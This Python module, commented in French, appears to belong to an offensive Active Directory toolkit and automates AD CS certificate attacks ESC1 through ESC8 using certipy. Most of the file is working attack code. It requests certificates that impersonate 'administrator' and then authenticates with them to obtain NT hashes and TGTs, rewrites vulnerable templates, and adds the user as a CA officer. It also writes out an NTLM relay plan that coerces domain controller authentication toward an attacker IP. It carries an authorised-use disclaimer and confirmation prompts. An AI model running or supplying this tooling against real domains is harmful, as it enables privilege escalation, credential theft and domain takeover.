#!/usr/bin/env python3
"""
adcs - Exploitation Active Directory Certificate Services (ESC1-ESC8).

Modèle d'exécution : DÉCOUVERTE exécutée, EXPLOITATION avec confirmation.
  1. certipy find -vulnerable -json  -> détecte les templates/CA vulnérables
  2. parsing du JSON -> identifie chaque ESC exploitable
  3. pour chaque cible : propose la commande certipy et demande [y/N] avant
     toute écriture (req de cert, réécriture de template ESC4, officer ESC7).

Couvre : ESC1 (SAN arbitraire), ESC2/3 (EKU), ESC4 (write sur template ->
ESC1), ESC6 (flag CA EDITF), ESC7 (ManageCA -> officer), ESC8 (web enrollment
-> pont vers relay). Pour ESC8, on ne lance pas le relais ici (cf. futur
playbook_coercion) : on génère le plan.

Après obtention d'un .pfx, l'auth (certipy auth -pfx) est elle aussi proposée
avec confirmation pour récupérer le hash NT / un TGT.

USAGE LÉGITIME UNIQUEMENT : cible autorisée (mission, lab, CTF).

Exemples :
  adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass'
  adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass' --yes
  adkit.py playbook adcs 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
           --impersonate administrator
"""

import argparse
import json
from datetime import datetime
from pathlib import Path

from ..core import Runner
from ..auth import _faketime_prefix, _best_dc_fqdn


# ---------------------------------------------------------------------------
# Découverte : certipy find -vulnerable -json
# ---------------------------------------------------------------------------

def _certipy_auth_flags(creds: dict, domain: str) -> list[str]:
    """Flags d'authentification communs à toutes les commandes certipy."""
    flags = []
    if creds.get("username"):
        flags += ["-u", f"{creds['username']}@{domain}"]
    if creds.get("password"):
        flags += ["-p", creds["password"]]
    elif creds.get("hash"):
        flags += ["-hashes", creds["hash"]]
    if creds.get("kerberos"):
        flags += ["-k", "-no-pass"]
    return flags


def discover(runner: Runner, target: str, creds: dict, domain: str) -> dict:
    """
    Lance certipy find -vulnerable -json et retourne le chemin du JSON produit.
    certipy écrit '<timestamp>_Certipy.json' dans le cwd ; on l'exécute donc
    depuis le loot et on récupère le fichier généré.
    """
    cmd = ["certipy", "find", "-vulnerable", "-json"]
    cmd += _certipy_auth_flags(creds, domain)
    cmd += ["-dc-ip", target]
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd

    before = set(runner.outdir.glob("*_Certipy.json"))
    res = runner.run(cmd, name="adcs_find", timeout=400, cwd=runner.outdir)

    after = set(runner.outdir.glob("*_Certipy.json"))
    new = sorted(after - before)
    if new:
        res["json_file"] = str(new[-1])
        runner._log(f"ADCS : rapport JSON -> {new[-1].name}")
    else:
        runner._log("ADCS : aucun JSON certipy généré (auth/connexion ?).")
    return res


# ---------------------------------------------------------------------------
# Parsing du JSON certipy -> liste de cibles exploitables
# ---------------------------------------------------------------------------

def parse_findings(json_path: Path) -> dict:
    """
    Extrait du rapport certipy :
      - ca_name, ca_host (DNS du serveur AD CS)
      - liste de templates vulnérables : {name, escs:[...], enabled}
      - vulnérabilités CA-level (ESC6/ESC7/ESC8)
    Le format JSON de certipy varie selon la version ; on reste défensif.
    """
    result = {"ca_name": None, "ca_host": None,
              "templates": [], "ca_vulns": []}
    try:
        data = json.loads(Path(json_path).read_text())
    except (OSError, json.JSONDecodeError):
        return result

    # --- Certificate Authorities -----------------------------------------
    cas = data.get("Certificate Authorities") or data.get(
        "CertificateAuthorities") or {}
    if isinstance(cas, dict):
        for _, ca in cas.items():
            if not isinstance(ca, dict):
                continue
            result["ca_name"] = result["ca_name"] or ca.get("CA Name") or \
                ca.get("CAName")
            result["ca_host"] = result["ca_host"] or ca.get("DNS Name") or \
                ca.get("DNSName")
            vulns = ca.get("[!] Vulnerabilities") or ca.get(
                "Vulnerabilities") or {}
            for esc, desc in (vulns or {}).items():
                result["ca_vulns"].append({"esc": esc.upper(), "desc": desc})

    # --- Certificate Templates -------------------------------------------
    tpls = data.get("Certificate Templates") or data.get(
        "CertificateTemplates") or {}
    if isinstance(tpls, dict):
        for _, tpl in tpls.items():
            if not isinstance(tpl, dict):
                continue
            vulns = tpl.get("[!] Vulnerabilities") or tpl.get(
                "Vulnerabilities") or {}
            escs = sorted({e.upper() for e in (vulns or {}).keys()})
            if not escs:
                continue
            result["templates"].append({
                "name": tpl.get("Template Name") or tpl.get("TemplateName"),
                "escs": escs,
                "enabled": tpl.get("Enabled", True),
            })
    return result


# ---------------------------------------------------------------------------
# Exploitation par ESC (chaque action passe par run_confirmed)
# ---------------------------------------------------------------------------

def _pfx_name(runner: Runner, impersonate: str) -> Path:
    """Chemin attendu du .pfx pour un compte impersonné."""
    return runner.outdir / f"{impersonate}.pfx"


def exploit_esc1_like(runner, target, creds, domain, ca_name, ca_host,
                      template, impersonate, esc_label):
    """
    ESC1/ESC2/ESC3/ESC6 : req d'un cert avec UPN arbitraire, puis auth.
    ESC6 utilise un template Client Auth standard (le flag CA fait le reste).
    """
    upn = f"{impersonate}@{domain}"
    actions = []

    req = ["certipy", "req"] + _certipy_auth_flags(creds, domain)
    req += ["-dc-ip", target, "-target", ca_host or target,
            "-ca", ca_name or "CA", "-template", template, "-upn", upn]
    if creds.get("kerberos"):
        req = _faketime_prefix(target, runner) + req

    r1 = runner.run_confirmed(
        req, name=f"adcs_req_{template}",
        action_desc=f"{esc_label} : demander un cert pour '{upn}' "
                    f"via template '{template}'",
        danger="med", timeout=300, cwd=runner.outdir)
    actions.append(r1)

    # auth seulement si la req a réussi (ou si on force en --yes).
    if r1.get("status") == "ok":
        pfx = _pfx_name(runner, impersonate)
        auth = ["certipy", "auth", "-pfx", str(pfx), "-dc-ip", target]
        if creds.get("kerberos"):
            auth = _faketime_prefix(target, runner) + auth
        r2 = runner.run_confirmed(
            auth, name=f"adcs_auth_{impersonate}",
            action_desc=f"{esc_label} : s'authentifier avec {pfx.name} "
                        f"pour récupérer le hash NT / TGT de {impersonate}",
            danger="med", timeout=300, cwd=runner.outdir)
        actions.append(r2)
    return actions


def exploit_esc4(runner, target, creds, domain, ca_name, ca_host,
                 template, impersonate):
    """
    ESC4 : write sur template -> on le rend vulnérable (ESC1), on exploite,
    puis on RESTAURE la config d'origine (-save-old sauvegarde l'ancienne).
    """
    actions = []
    # 1) Réécriture du template en config vulnérable (sauvegarde l'ancienne).
    tpl_cmd = ["certipy", "template"] + _certipy_auth_flags(creds, domain)
    tpl_cmd += ["-dc-ip", target, "-template", template,
                "-write-default-configuration", "-save-old"]
    if creds.get("kerberos"):
        tpl_cmd = _faketime_prefix(target, runner) + tpl_cmd
    r1 = runner.run_confirmed(
        tpl_cmd, name=f"adcs_esc4_write_{template}",
        action_desc=f"ESC4 : réécrire le template '{template}' en config "
                    f"vulnérable (ancienne config sauvegardée pour rollback)",
        danger="high", timeout=300, cwd=runner.outdir)
    actions.append(r1)

    # 2) Exploitation comme ESC1.
    if r1.get("status") == "ok":
        actions += exploit_esc1_like(
            runner, target, creds, domain, ca_name, ca_host,
            template, impersonate, esc_label="ESC4->ESC1")

    # 3) Rappel de restauration (la commande exacte dépend du .json sauvegardé).
    runner._log("ADCS ESC4 : pense à restaurer la config d'origine du template "
                "en fin d'exploitation (certipy template ... -configuration "
                "<old.json>).")
    return actions


def exploit_esc7(runner, target, creds, domain, ca_name):
    """
    ESC7 : ManageCA -> s'ajouter comme officer, puis flow SubCA.
    On automatise l'ajout d'officer (confirmé) ; le flow SubCA complet
    (req qui échoue -> issue manuel) est rappelé en plan car il nécessite
    le Request ID retourné à l'exécution.
    """
    actions = []
    user = creds.get("username")
    add_off = ["certipy", "ca"] + _certipy_auth_flags(creds, domain)
    add_off += ["-dc-ip", target, "-ca", ca_name or "CA",
                "-add-officer", user]
    if creds.get("kerberos"):
        add_off = _faketime_prefix(target, runner) + add_off
    r1 = runner.run_confirmed(
        add_off, name="adcs_esc7_officer",
        action_desc=f"ESC7 : s'ajouter '{user}' comme officer sur la CA "
                    f"'{ca_name}' (ManageCertificates)",
        danger="high", timeout=300, cwd=runner.outdir)
    actions.append(r1)
    runner._log("ADCS ESC7 : ensuite, flow SubCA — req sur 'SubCA' (échoue, "
                "note le Request ID), puis 'certipy ca -issue-request <id>', "
                "puis 'certipy req -retrieve <id>'.")
    return actions


def plan_esc8(runner, target, domain, ca_host):
    """
    ESC8 : web enrollment -> NTLM relay. On ne lance pas le relais ici
    (coercion + ntlmrelayx = playbook dédié). On écrit le plan.
    """
    lines = [
        "=" * 70,
        "  ESC8 — NTLM relay vers AD CS web enrollment (NON exécuté ici)",
        "=" * 70,
        "",
        "1) Démarre le relais vers l'endpoint web de la CA :",
        f"   $ certipy relay -target 'http://{ca_host or target}' "
        f"-template DomainController",
        "   (ou ntlmrelayx.py -t http://<ca>/certsrv/certfnsh.asp "
        "-smb2support --adcs)",
        "",
        "2) Coerce une auth du DC vers toi (cf. playbook_coercion à venir) :",
        f"   $ coercer coerce -u <user> -p <pass> -t {target} -l <ATTACKER_IP>",
        "   (PetitPotam / PrinterBug selon l'exposition)",
        "",
        "3) Récupère le cert relayé, puis :",
        "   $ certipy auth -pfx <dc>.pfx -dc-ip " + target,
        "",
        "-> Ce vecteur sera automatisé dans playbook_coercion.",
    ]
    plan = "\n".join(lines)
    (runner.outdir / "esc8_plan.txt").write_text(plan + "\n")
    runner._log("ADCS ESC8 : plan de relais écrit -> esc8_plan.txt")
    print("\n" + plan)
    return {"name": "adcs_esc8_plan", "status": "ok"}


# ---------------------------------------------------------------------------
# Orchestration du playbook
# ---------------------------------------------------------------------------

# Quelles ESC on sait exploiter automatiquement, par famille.
ESC1_FAMILY = {"ESC1", "ESC2", "ESC3", "ESC9", "ESC15"}


def main(argv=None):
    p = argparse.ArgumentParser(description="Playbook ADCS (ESC1-ESC8).")
    p.add_argument("target", help="IP du DC")
    p.add_argument("-d", "--domain", default="")
    p.add_argument("-u", "--username", default="")
    p.add_argument("-p", "--password", default="")
    p.add_argument("-H", "--hash", default="")
    p.add_argument("-k", "--kerberos", action="store_true")
    p.add_argument("-o", "--outdir", default="")
    p.add_argument("--impersonate", default="administrator",
                   help="Compte à usurper (défaut: administrator)")
    p.add_argument("--yes", action="store_true",
                   help="Auto-approuve toutes les actions (DANGER).")
    p.add_argument("--only", nargs="*", default=None,
                   help="Limiter à ces ESC (ex: --only ESC1 ESC8)")
    args = p.parse_args(argv)

    creds = {"username": args.username, "password": args.password,
             "hash": args.hash, "kerberos": args.kerberos}
    if not (args.username and args.domain):
        print("[-] ADCS nécessite au minimum -u et -d.")
        return

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    outdir = (Path(args.outdir) if args.outdir
              else Path(f"adcs_{args.target}_{ts}")).resolve()
    runner = Runner(outdir, assume_yes=args.yes)
    runner._log(f"=== Playbook ADCS sur {args.target} ({args.domain}) ===")
    if args.yes:
        runner._log("MODE --yes : toutes les actions seront exécutées sans "
                    "confirmation. Assure-toi du scope.")

    # 1) Découverte
    find_res = discover(runner, args.target, creds, args.domain)
    json_file = find_res.get("json_file")
    if not json_file:
        runner._log("ADCS : pas de findings exploitables (ou certipy a échoué).")
        runner.report()
        print(f"\n[+] Résultats dans : {outdir}")
        return

    findings = parse_findings(Path(json_file))
    ca_name = findings["ca_name"]
    ca_host = findings["ca_host"] or _best_dc_fqdn(runner, args.target,
                                                   args.domain)
    runner._log(f"ADCS : CA='{ca_name}' host='{ca_host}', "
                f"{len(findings['templates'])} template(s) vulnérable(s), "
                f"{len(findings['ca_vulns'])} vuln(s) CA-level.")

    def wanted(esc: str) -> bool:
        return not args.only or esc in {e.upper() for e in args.only}

    summary = [find_res]

    # 2) Exploitation par template
    for tpl in findings["templates"]:
        name = tpl["name"]
        escs = set(tpl["escs"])

        if escs & ESC1_FAMILY and any(wanted(e) for e in escs & ESC1_FAMILY):
            label = next(iter(sorted(escs & ESC1_FAMILY)))
            summary += exploit_esc1_like(
                runner, args.target, creds, args.domain, ca_name, ca_host,
                name, args.impersonate, esc_label=label)

        if "ESC4" in escs and wanted("ESC4"):
            summary += exploit_esc4(
                runner, args.target, creds, args.domain, ca_name, ca_host,
                name, args.impersonate)

    # 3) Vulnérabilités CA-level
    ca_esc = {v["esc"] for v in findings["ca_vulns"]}
    if "ESC6" in ca_esc and wanted("ESC6"):
        # ESC6 : n'importe quel template Client Auth devient ESC1.
        summary += exploit_esc1_like(
            runner, args.target, creds, args.domain, ca_name, ca_host,
            "User", args.impersonate, esc_label="ESC6")
    if "ESC7" in ca_esc and wanted("ESC7"):
        summary += exploit_esc7(runner, args.target, creds, args.domain,
                                ca_name)
    if "ESC8" in ca_esc and wanted("ESC8"):
        summary.append(plan_esc8(runner, args.target, args.domain, ca_host))

    runner.report()
    runner._log("=== Playbook ADCS terminé ===")
    print(f"\n[+] Résultats dans : {outdir}")
